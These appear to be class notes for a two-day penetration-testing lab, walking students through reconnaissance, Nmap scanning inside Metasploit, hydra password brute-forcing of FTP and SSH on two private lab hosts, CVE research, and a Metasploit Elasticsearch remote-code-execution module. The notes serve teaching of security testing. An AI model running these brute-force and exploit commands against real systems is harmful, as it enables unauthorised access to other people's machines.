# Day 1
* Choose a lab setup (for after class setup)
## Reconnaissance 
* Capture user information to build user list
* As we go populate artifact sheet https://docs.google.com/spreadsheets/d/1YprfmzROSUkqpAfGRdNfcSO8mM0FarOXRJ6gg8rVGdg/edit?usp=sharing
## Recon of website expsec.us
* Collect social media or public data
## Load Kali 
* Load user list into Kali with wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* cat expsecusers.txt 
## Load password list into Kali
* https://www.kali.org/tools/seclists/
# Homework: test lab setup & shutdown machine after testing
# Day 2

## Scan, Colllect & Document what services are we running on victims?
### Victim IP addresses: 10.0.0.10 & 10.0.0.21 (2)
### Using Metasploit and Nmap together as a scanner

* IN KALI
* 	@ $
* 		bash
* 		sudo -i
* 	@ root
* 		msfconsole
* 	@ msf6>
* 		color true
* 		db_nmap -sS -A 10.0.0.10-21
* 		services
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* 	Copy output to Vulnerability 1 tab (still unconfirmed)
* 	Reformat
* IN KALI
* 	@ msf6>
* 		exit
* !!!done!!!
### Upload large password lists & expsec possible user list
* IN KALI
* 	@ root
* 		apt -y install seclists
* 		seclists -h
* Upload expsec possible user list & custom password list
* Shortcut: I put cleaned expsec (this takes planning & process)
* User list on AWS S3
* ` Using wget & moving into correct directory
* IN KALI
* 	@ root
* 		wget https://ceh-v11-20220609.s3.amazonaws.com/expsecusers.txt
* 		mv expsecusers.txt /usr/share/seclists/Usernames/
* 		wget https://ceh-v11-20220609.s3.amazonaws.com/expsec-passwords.txt
* 		mv expsec-passwords.txt /usr/share/seclists/Passwords/
* !!!done!!!	
### Password Guessing against 2 targets running FTP & SSH
* Using hydra
* From Scan: Port 21 & 22 are open on .10 & .21
* From seclist we have multiple list (one real short, one fake because the lab can't take 122 hrs)
* make a targets list
* IN KALI
* 	@ root
* 		echo '10.0.0.10:21' >> targetsFTP.txt
* 		echo '10.0.0.21:21' >> targetsFTP.txt
* 		echo '10.0.0.10:22' >> targetsSSH.txt && echo '10.0.0.21:22' >> targetsSSH.txt	
* 		cat targetsFTP.txt
* 		cat targetsSSH.txt
* you are in /usr/share/seclist (you should see 2 target files)
* 		ls
* Use 1 famous list of passwords & a custom list
* How long does first take?
* 		hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/xato-net-10-million-passwords-100.txt -M targetsFTP.txt ftp
* 		hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsFTP.txt ftp	
* 		hydra -L ./Usernames/expsecusers.txt  -P ./Passwords/expsec-passwords.txt -M targetsSSH.txt ssh		
* Who do we get?
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* 	Copy output to Vuln tab (still unconfirmed)
* 	Reformat
* !!!done!!!	
### Vulnerability search: for three found
* 	ProFTPD 1.3.5
* 	Oracle Glassfish Application Server
* 	wap-wsp
* Research using:
* 	https://nvd.nist.gov/vuln/search or https://www.cvedetails.com/
* 	https://www.exploit-db.com/
* Document
* IN Artifact repository Manually (google sheet/ your copy and paste)
* !!!done!!!
### Exploit
* We have SSH so we can do anything. But we are not.
* Start a SSH instance and escalate priv.
* IN KALI
* 	@ root
* 		ssh -
* Exploit port 9200
* IN KALI
* 	@ msf6>
* 	? what services have we captured
* 		services
* 	? use exploit (CVE-2014-3120)
* I am not giving you the settings for set ( you must think and apply what you have learned)
* 		use exploit/multi/elasticsearch/script_mvel_rce
* 		set RHOST
* 		set LHOST
* 		set RPORT
* 		set LPORT
* normally we set PAYLOAD  but we are trying to verify exploit only
* 		run
* !!!done!!!
## Repeat this 300 times and you have a full penetration test.
